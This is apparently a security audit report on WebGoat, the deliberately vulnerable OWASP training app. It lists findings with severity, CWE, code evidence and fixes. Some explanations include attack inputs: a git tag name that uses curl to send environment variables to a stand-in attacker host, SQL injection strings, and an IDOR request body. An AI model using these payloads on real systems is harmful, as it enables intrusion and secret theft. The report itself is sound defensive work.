
## .github/workflows/build.yml

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs (supply-chain risk)
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-829
- **Evidence**:
```
-   name: Checkout git repository
    uses: actions/checkout@v7
...
-   name: Setup python
    uses: actions/setup-python@v7
...
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All third-party actions (`actions/checkout`, `actions/setup-python`, `pre-commit/action`, `pre-commit-ci/lite-action`) are referenced by mutable version tags rather than full-length commit SHAs. If any of these upstream repositories is compromised (or a maintainer moves/repoints a tag), the malicious code runs automatically on every push and pull request in this repo's CI with access to the runner environment and the `GITHUB_TOKEN` — enabling secret exfiltration, source-code tampering, or attacks on downstream artifacts. GitHub's security-hardening guidance explicitly requires pinning third-party actions to a full 40-character commit SHA (e.g., `uses: actions/checkout@<full-sha>`). This workflow runs on `pull_request` events, i.e., on code contributed by untrusted fork authors, which raises the value of the CI runner as an attack target.

### [LOW] Workflow grants unrestricted default `GITHUB_TOKEN` permissions (no `permissions:` block)
- **File**: `.github/workflows/build.yml:2`
- **CWE**: CWE-272
- **Evidence**:
```
name: "Main / Pull requests build"
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
    push:
        branches:
            - main
```
- **Explanation**: The workflow defines no top-level or job-level `permissions:` block, so the automatic `GITHUB_TOKEN` receives the repository's default workflow permissions. If the repository (or organization) is configured with the read/write default, the token available to these jobs — including during builds of untrusted pull-request code and when executing third-party actions — can modify repository contents, alter workflow definitions, and upload/replace releases or packages. Combined with the untagged-SHA third-party actions above, a single compromised action gains write access to the repository. Explicitly scoping to least privilege (e.g., `permissions: contents: read` at workflow level) eliminates this escalation path.

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in `run:` steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
- name: "Set labels for ${{ github.ref }}"
  run: |
    echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
    WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
    echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
- name: Build with Maven
  run: |
    mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow triggers on any pushed tag matching `v*`, and `github.ref_name` (the tag name) is interpolated with `${{ }}` directly into a `bash` script. Git ref names may contain shell metacharacters (`$`, backticks, `;`, `|`, `&`, `(`, `)`, quotes — spaces are the only real obstacle and are bypassable with `${IFS}`). Anyone able to push a tag (write access, or a compromised maintainer/bot account) can push e.g. `v1.0$(curl${IFS}-d${IFS}"$(printenv)"${IFS}https://attacker.tld)`, which executes arbitrary commands on the runner. Because the `release` environment is attached at job level, the injected code runs with access to `DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN` (push rights to the official `webgoat/webgoat` images — enabling a supply-chain attack on downstream users) and the `GITHUB_TOKEN` with `contents: write`/`pull-requests: write` (allowing repo tampering and forged releases). The attacker-controlled value also flows into line 30 (`-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`, Maven argument injection) and into commit messages/PR titles at lines 117/124. Fix by passing the tag via an environment variable (`env: TAG: ${{ github.ref_name }}`) and quoting `"$TAG"` instead of direct `${{ }}` interpolation, and/or restricting tag creation via rulesets.

### [MEDIUM] Third-party actions pinned to mutable version tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
- name: "Create release"
  uses: softprops/action-gh-release@v3
```
```
- name: Push the changes to new branch
  uses: devops-infra/action-commit-push@v1.5.0
  with:
      github_token: "${{ secrets.GITHUB_TOKEN }}"
```
```
- name: Create PR
  uses: devops-infra/action-pull-request@v1.4.0
  with:
      github_token: "${{ secrets.GITHUB_TOKEN }}"
```
- **Explanation**: The workflow depends on third-party actions (`softprops/action-gh-release@v3`, `devops-infra/action-commit-push@v1.5.0`, `devops-infra/action-pull-request@v1.4.0`, plus the `docker/*` actions at lines 47–61 and 74) referenced by mutable, movable version tags. If any of these upstream repositories (or the maintainer accounts, particularly of the small `devops-infra` actions) is compromised, the attacker's malicious action version is automatically executed in this pipeline. It would receive the `GITHUB_TOKEN` with `contents: write`/`pull-requests: write` (lines 115, 123) and, in the `release` environment, the `DOCKERHUB_TOKEN` secret (lines 57–58), allowing silent exfiltration of credentials, tampering with releases, or poisoning of the published Docker images. Pin all third-party actions to a full 40-character commit SHA (optionally with a version comment) to make the dependency immutable.

## Dockerfile

### [LOW] Base image referenced by mutable tag without digest pinning
- **File**: `Dockerfile:2`
- **CWE**: CWE-494
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is pinned only to a mutable tag (`25-jdk-noble`) rather than an immutable digest (`@sha256:...`). Any build of this Dockerfile silently trusts whatever content the registry currently serves for that tag. An attacker who compromises the Docker Hub account/registry path, or who can intercept the pull (e.g., in a CI runner with a misconfigured registry mirror), can re-point the tag to a backdoored image layer, which is then built into the shipped WebGoat container and executed as the `webgoat` user at runtime. Because the pull happens without any integrity verification, this is a supply-chain code-injection vector with impact equivalent to arbitrary code execution in the built image. Mitigation: pin the image by digest, pull through a trusted internal mirror, and verify signatures (e.g., cosign) in CI.

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 with known RCE deserialization CVEs
- **File**: `pom.xml:112`
- **CWE**: CWE-1104
- **Evidence**:
```
112      <xstream.version>1.4.5</xstream.version>
...
146        <dependency>
147          <groupId>com.thoughtworks.xstream</groupId>
148          <artifactId>xstream</artifactId>
149          <version>${xstream.version}</version>
150        </dependency>
...
333      <dependency>
334        <groupId>com.thoughtworks.xstream</groupId>
335        <artifactId>xstream</artifactId>
336      </dependency>
```
- **Explanation**: XStream 1.4.5 (2015-era) is pinned and declared at compile scope, so it is bundled into the shipped WebGoat artifact. This version predates XStream's security framework entirely — the default type blacklist was only introduced in 1.4.10 and the mandatory allow-list in 1.4.18 — meaning it will instantiate arbitrary classes found in input XML with no restrictions. It is affected by numerous critical deserialization vulnerabilities (CVE-2021-21344, CVE-2021-21346, CVE-2021-29505, CVE-2021-39139–39154, CVE-2022-40151–40156, CVE-2022-41966, CVSS up to 9.8) that allow arbitrary code execution, SSRF, or DoS when attacker-controlled XML is deserialized. Any code path in the application (e.g., the insecure-deserialization lesson endpoints, which intentionally accept user-supplied XML) that feeds untrusted input into XStream 1.4.5 gives an attacker remote code execution with the privileges of the application process. Fix: upgrade to XStream ≥ 1.4.21 and configure an explicit type allow-list via `XStream#allowTypes` before processing any untrusted input.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure deserialization gadget executing OS commands from attacker-controlled stream
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502
- **Evidence**:
```java
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: This class performs an action with side effects (spawning an OS process) inside `readObject`, making it a deserialization gadget. Any code path in the application that deserializes attacker-supplied data (endpoint accepting a serialized Java object, cookie, base64 blob, message queue, etc.) lets an attacker craft a `VulnerableTaskHolder` payload that executes commands on the server during deserialization. The built-in "protections" are ineffective because every field comes from the attacker-controlled stream: the "outdated" check at lines 54–60 is bypassed simply by serializing `requestedExecutionTime = LocalDateTime.now()`, and the guard at lines 63–64 only restricts the command to `sleep`/`ping` variants shorter than 22 characters — it does not prevent execution. Impact: server-side command execution (e.g., `ping -c1 internal-host` for network probing/pingback, long `sleep` values for thread-pool exhaustion/DoS), which also proves code execution and can be leveraged for further attacks. The class should never execute commands from deserialized state; deserialization of untrusted data should be replaced with a safe format (JSON) or a filter (e.g., `ObjectInputFilter`) that excludes this class.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and verified without hashing (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-261
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Registering `NoOpPasswordEncoder` (deprecated by Spring Security for exactly this reason) makes the `UserService`/`AuthenticationManagerBuilder` store and compare user passwords in plaintext. Any read access to the user store (SQL injection elsewhere, database backup, log leak) immediately yields every user's working credential, including for the `WEBGOAT_ADMIN` account. It also means there is no salt/work factor, enabling offline reuse and password-reuse attacks against other systems. A proper `BCryptPasswordEncoder`/`DelegatingPasswordEncoder` should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is turned off for the entire application while authentication relies on a `JSESSIONID` cookie (form login at lines 57-64). Any state-changing endpoint reachable by an authenticated user (profile changes, lesson actions, admin/service endpoints) can be invoked cross-site: an attacker hosts a page that auto-submits a form or `fetch` request to the victim's session, and the browser attaches the session cookie with no anti-CSRF token to reject it. Impact includes unauthorized actions performed as the victim, and even forced logout (the logout URL at line 70 is likewise CSRF-able).

### [MEDIUM] Security response headers fully disabled (clickjacking, MIME-sniffing, no CSP/HSTS)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-1021
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes all of Spring Security's default protections: no `X-Frame-Options`/`frame-ancestors` (pages can be framed and clickjacked, e.g. tricking a logged-in user into clicking admin/lesson actions), no `X-Content-Type-Options: nosniff` (browsers may MIME-sniff user-uploaded content into script execution), no `Content-Security-Policy`, no `Cache-Control` on sensitive pages (authenticated pages can be cached on shared machines), and no HSTS. This is an intentional weakening of browser-side protections that compounds the disabled CSRF above.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-200
- **Evidence**:
```java
                          "/registration",
                          "/register.mvc",
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: The whole `/actuator/**` path is whitelisted for anonymous users. Any actuator endpoint enabled in the application configuration (e.g. `/actuator/env`, `/actuator/configprops`, `/actuator/heapdump`, `/actuator/beans`, `/actuator/mappings`) is then reachable unauthenticated, disclosing internal configuration, environment variables and secrets (database credentials, API keys), session/heap contents, and internal route information used to plan further attacks. Operational endpoints such as `/actuator/shutdown` or `/actuator/logfile` would additionally allow denial of service or log tampering. Actuator access should be restricted to an administrative role or a separate management network.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Mass assignment of `Email` lets any user inject spoofed emails into any other user's mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-915
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint binds the entire `Email` object from the request body and persists it without any check that the authenticated user is the recipient or is authorized to send mail. Only `time` is server-controlled (`@JsonIgnore`); `recipient`, `sender`, `title`, and `contents` are fully attacker-supplied. Since `mail()` (line 38) serves whatever matches `findByRecipientOrderByTimeDesc(username)`, any authenticated user can set `recipient` to any other username and have arbitrary attacker-crafted content appear in the victim's mailbox UI — including a forged `sender`. This enables targeted in-platform phishing (e.g., fake lesson or password-reset emails with attacker-controlled links) and, if the `mailbox` template renders the email fields unescaped, stored XSS in the victim's session.

### [HIGH] `DELETE /mail` wipes the mailboxes of all users instead of the caller's own
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete operation is not scoped to the authenticated principal: `deleteAll()` removes every email for every user in the repository. Any authenticated user can destroy the entire mailbox store with a single request, causing irreversible data loss and denial of the mailbox feature for all users (including lesson emails needed by other users). The endpoint should perform an authorization check and delete only the caller's mail, e.g. `mailboxRepository.deleteByRecipient(authentication.getName())`.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] SQL injection in dynamic `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is attacker-controlled (it flows from `addUser`, the registration path) and is concatenated directly into a DDL statement executed via `JdbcTemplate.execute` (no parameter binding is possible here and no escaping/validation is applied). A username such as `foo" authorization dba; <arbitrary SQL> --` terminates the quoted identifier and injects additional statements; the H2 JDBC driver executes semicolon-chained statements in a single `execute()` call. An unauthenticated attacker can therefore run arbitrary SQL against the database (read/exfiltrate or overwrite all user credentials, drop/alter schemas) and, using H2 features such as `CREATE ALIAS ... AS` (compiled Java) or `RUNSCRIPT`, escalate to remote code execution on the server. The username must be validated against a strict allowlist (e.g., `[a-zA-Z0-9_-]+`) before being used as an identifier.

### [HIGH] Passwords stored and reset in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```
   90     * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   91     *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
   ...
   99      userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The code explicitly documents that the new password is persisted "as-is" because the application uses `NoOpPasswordEncoder`; `addUser` (line 47) likewise stores the raw password. Combined with the SQL injection above, a backup leak, or any read access to the user table (e.g., via `getAllUsers`), an attacker recovers every user's working credential in clear text, enabling mass account compromise and credential reuse attacks. Passwords must be hashed with a strong adaptive scheme (BCrypt/Argon2) and never stored reversibly.

### [HIGH] Password overwrite of existing accounts via re-registration
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:46-47`
- **CWE**: CWE-620
- **Evidence**:
```
  46      var userAlreadyExists = userRepository.existsByUsername(username);
  47      var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: The existence check only gates creation of the progress tracker/lessons (see the comment on line 51: "if user previously existed it will not get another tracker"); the `save` call is executed unconditionally. Since `WebGoatUser` is keyed by username, re-submitting registration for an existing username updates that user's record with the attacker-supplied password. An unauthenticated attacker can therefore take over any account — including administrative ones — simply by "registering" the victim's username with a new password, without knowing or verifying the current one. Registration must reject existing usernames, and any password change must require the current password or an authorized session/token.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via omitted security-question parameters in account verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287
- **Evidence**:
```java
    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
```
- **Explanation**: The verification logic only rejects an answer when the expected parameter name is present *and* the value is wrong. The checks are skipped entirely when the expected keys are absent. An attacker who is prompted for the two security questions simply submits two entries under different parameter names (e.g., `secQuestion2=x&secQuestion3=y` or any other two keys). The size check on line 59 (`entrySet().size() != 2`) passes, both `containsKey` guards evaluate to `false` so the answer comparisons never run, and `verifyAccount` returns `true` — the security-question challenge is bypassed without knowing any answer. Additionally, the `userId` argument is never used to look up per-user answers, so the same trivially-bypassed check applies to any account, enabling full account takeover at the account-recovery step (broken authentication).

### [LOW] Hard-coded security-question answers in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:14-25`
- **CWE**: CWE-798
- **Evidence**:
```java
  // simulating database storage of verification credentials
  private static final Integer verifyUserId = 1223445;
  private static final Map<String, String> userSecQuestions = new HashMap<>();

  static {
    userSecQuestions.put("secQuestion0", "Dr. Watson");
    userSecQuestions.put("secQuestion1", "Baker Street");
  }
```
- **Explanation**: The verification credentials (security-question answers) are hard-coded in the source and shared globally for all verification attempts. Anyone with access to the binary, source repository, or decompiled artifact knows the answers to the account-verification challenge, defeating the check independently of the logic flaw above. Verification secrets should be stored per-user as salted hashes in a database, not as compile-time constants.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string concatenation into PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:44`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the SQL is built by concatenating the raw, attacker-controlled request parameters `username_login` and `password_login` directly into the query string, so the statement is not parameterized and offers no protection. The `username_login` value is constrained by the `"Larry".equals(username_login)` check on line 39, but `password_login` is only checked for non-emptiness (line 36) and is fully attacker-controlled. An attacker sends `username_login=Larry&password_login=' OR '1'='1`, producing:

  `select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'`

  Since `AND` binds tighter than `OR`, the predicate evaluates to true, `resultSet.next()` succeeds, and the login is bypassed without knowing the password, causing the secret flag (`flags.getFlag(5)`) to be returned in the response (line 53). Depending on the underlying database, UNION-based payloads (e.g., `' UNION SELECT ... --`) injected through `password_login` could also exfiltrate arbitrary data from other tables accessible to the application's DB user. The fix is to bind both values with `?` placeholders via `setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key generation randomly selects weak public exponents (e = 3, 5, 17, 257)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-42`
- **CWE**: CWE-326
- **Evidence**:
```java
private static final BigInteger[] FERMAT_PRIMES = {
  BigInteger.valueOf(3),
  BigInteger.valueOf(5),
  BigInteger.valueOf(17),
  BigInteger.valueOf(257),
  BigInteger.valueOf(65537)
};

public static KeyPair generateKeyPair()
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
  KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
  RSAKeyGenParameterSpec kpgSpec =
      new RSAKeyGenParameterSpec(
          2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
  keyPairGenerator.initialize(kpgSpec);
```
- **Explanation**: `generateKeyPair()` randomly picks the RSA public exponent from a pool that includes 3, 5, 17 and 257, so ~80% of generated keys use a non-standard, weak exponent. NIST SP 800-56B and BSI TR-02102 require e ≥ 65537 precisely because small exponents enable practical attacks: Håstad's broadcast attack (same message encrypted to multiple recipients with e=3 recovers the plaintext by cube-rooting without padding), low-exponent padding-orchestra/fault attacks, and Bleichenbacher-style PKCS#1 v1.5 signature forgery against weak verifiers. Keys produced by this utility (used for signing/verifying messages in the application) are therefore weaker than the 2048-bit size suggests, and any consumer relying on these keys inherits the degraded security. The code should always use 65537 (the commented-out `keyPairGenerator.initialize(2048)` did exactly that).

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Unsalted MD5 used to hash secrets (broken cryptographic algorithm)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
      MessageDigest md = MessageDigest.getInstance("MD5");
      md.update(secret.getBytes());
      byte[] digest = md.digest();
      md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The "secret" is hashed with MD5, a cryptographically broken fast hash, without any salt, and the resulting hash is handed to the client via `/crypto/hashing/md5`. An attacker who obtains the hash can reverse it in seconds using rainbow tables or brute force (billions of guesses/sec on commodity GPUs), recovering the underlying secret. The shared helper `getHash()` (lines 83–88) propagates the same weak primitive to any caller. If this pattern were used to protect real password-like values, every protected credential would be trivially crackable; a password hashing scheme (e.g., Argon2/bcrypt/scrypt with per-value salts) is required instead.

### [LOW] Security-relevant value chosen with non-cryptographic `java.util.Random`
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```
      String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is seeded from wall-clock time and is fully predictable; the same flaw exists at line 55 in `getSha256()`. An attacker who can estimate the creation time of the session can reproduce the PRNG stream and predict which secret was selected, without needing to crack the hash. Values used in a security context must be selected with `SecureRandom`. The practical impact here is bounded (the candidate pool is only 5 entries), but the pattern is an insecure-randomness weakness.

### [LOW] Hardcoded weak secrets answerable without cracking any hash
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The secrets whose hashes the client must "crack" are hardcoded, well-known dictionary passwords. Anyone with access to the source (or willing to make at most 5 guesses against the unthrottled `POST /crypto/hashing` endpoint, which even discloses via the `"crypto-hashing.oneok"` feedback which half is correct) can produce valid answers without performing any cryptanalysis, defeating the control the hashes are meant to exercise.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key disclosure via HTTP endpoint enabling signature forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:49`
- **CWE**: CWE-200
- **Evidence**:
```
      String privateKey = (String) request.getSession().getAttribute("privateKeyString");
      if (privateKey == null) {
        KeyPair keyPair = CryptoUtil.generateKeyPair();
        privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
        request.getSession().setAttribute("privateKeyString", privateKey);
        request.getSession().setAttribute("keyPair", keyPair);
      }
      return privateKey;
```
- **Explanation**: The `/crypto/signing/getprivate` endpoint hands the PEM-encoded RSA private key of the session key pair directly to the client on demand. The same key pair is the trust anchor for the security decision made in `/crypto/signing/verify` (line 70, `CryptoUtil.verifyMessage(modulus, signature, keyPair.getPublic())`). Because any authenticated user can retrieve the private key with a single request, the signature verification provides no authenticity guarantee: an attacker simply fetches the key, signs the modulus value with it, and submits the signature, which the server accepts — the verification control is trivially forgeable. If this key-distribution pattern were applied to non-ephemeral/production keys, it would additionally leak long-term private key material over the wire to every client.

### [LOW] Log injection through unsanitized user-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:66`
- **CWE**: CWE-117
- **Evidence**:
```
public AttackResult completed(
    HttpServletRequest request, @RequestParam String modulus, @RequestParam String signature) {
...
    log.warn("modulus {} incorrect", modulus);
```
- **Explanation**: The raw `modulus` request parameter is written to the application log without neutralizing control characters. An attacker can supply a value containing URL-encoded CRLF sequences (e.g., `%0d%0a`) that intentionally fails the modulus check, causing forged, attacker-crafted log entries (fake timestamps, levels, messages) to be written to the log file. This allows log forging that can mislead incident response, corrupt audit trails, or abuse downstream log-processing/SIEM parsers.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Remote Code Execution via Insecure Deserialization of User-Supplied Data
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
b64token = token.replace('-', '+').replace('_', '/');

try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The raw HTTP request parameter `token` is base64-decoded and passed directly to `ObjectInputStream.readObject()`. During deserialization, the `readObject()`/`readResolve()` logic of any class on the application classpath is executed *before* the `instanceof` check at line 46 ever runs, so that check cannot mitigate gadget exploitation. The classpath deliberately includes `org.dummy.insecure.framework.VulnerableTaskHolder`, whose `readObject()` implementation executes its `task` field via `Runtime.getRuntime().exec()`. An attacker simply POSTs a base64-encoded serialized `VulnerableTaskHolder` containing an arbitrary OS command to `/InsecureDeserialization/task`, achieving remote code execution on the server with the privileges of the application. The 3000–7000 ms timing window (lines 62-67) only controls whether the lesson reports "success"; it does not prevent execution — a payload such as `sleep 5; <arbitrary command>` both executes the command and passes the timing check. Impact: full server compromise by any user able to reach this endpoint.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifiers enable session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:29`
- **CWE**: CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are built from a monotonically increasing static counter (`++id`, seeded with a non-cryptographic `java.util.Random` value) concatenated with `Instant.now().toEpochMilli()`. The ID space is therefore deterministic: any attacker who obtains one legitimate session ID (e.g., by logging in themselves) can derive other live session IDs by simply incrementing the numeric prefix and pairing it with nearby timestamps. Because `authenticate()` (lines 40–44) marks any supplied ID found in the shared application-scoped `sessions` queue as `setAuthenticated(true)` with no binding to the client, the attacker can iterate candidate IDs and be authenticated as the victim whose session matches. The pool of hijackable authenticated sessions is continuously replenished by `authorizedUserAutoLogin()` (lines 55–61), which mints `setAuthenticated(true)` sessions without any credential check. Net impact: full session hijacking and impersonation of other users. Additionally, `java.util.Random` is not a CSPRNG, so even the initial seed is recoverable from observed outputs, further reducing ID entropy.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference – unauthorized modification of other users' profiles (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639
- **Evidence**:
```java
String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
// this is where it starts ... accepting the user submitted ID and assuming it will be the same
// as the logged in userId and not checking for proper authorization
...
UserProfile currentUserProfile = new UserProfile(userId);
if (userSubmittedProfile.getUserId() != null
    && !userSubmittedProfile.getUserId().equals(authUserId)) {
  // let's get this started ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  // we will persist in the session object for now in case we want to refer back or use it later
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The `PUT /IDOR/profile/{userId}` endpoint builds the target profile directly from the attacker-controlled `{userId}` path variable and applies attacker-supplied `color` and `role` values from the JSON request body. The only comparison performed is between the submitted `userId` and the session's authenticated user id — and when they **differ**, the update is applied anyway instead of being rejected. There is no authorization check verifying that the authenticated user owns the target profile or is permitted to edit other users' data. Any authenticated user can therefore send `PUT /IDOR/profile/{victimUserId}` with a body such as `{"userId":"<victimUserId>","role":0,"color":"red"}` to overwrite another user's profile and assign themselves (or the victim) a privileged role (`role <= 1`), which the code explicitly treats as the success condition. This is a classic IDOR / broken function-level authorization enabling horizontal privilege escalation and unauthorized data modification. (Note: this is the intentionally vulnerable WebGoat IDOR lesson endpoint, as the in-line comments acknowledge; in a production codebase this flaw would be a serious access-control defect requiring a server-side ownership/role check before applying the update.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] IDOR: profile returned for attacker-controlled `userId` without horizontal authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
